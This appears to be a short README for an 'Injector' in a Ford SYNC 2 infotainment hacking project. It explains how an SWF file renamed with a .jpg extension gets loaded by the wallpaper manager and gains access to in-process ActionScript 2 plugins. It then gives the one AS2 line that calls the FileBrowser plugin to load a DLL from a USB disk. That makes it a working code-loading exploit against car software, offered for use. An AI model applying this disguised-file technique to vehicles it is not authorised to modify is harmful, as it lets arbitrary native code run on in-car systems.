# Injector

An SWF saved as a `.jpg` extension (Ford's wallpaper manager picks
files by content type). Loaded, it has access to Ford's in-process AS2
plugins. It runs:

```as2
new _global.Plugins.FileBrowser.FileBrowserPlugin(
    "/USB Disk/sync2hacks/boot_shim.dll");
```

That's it.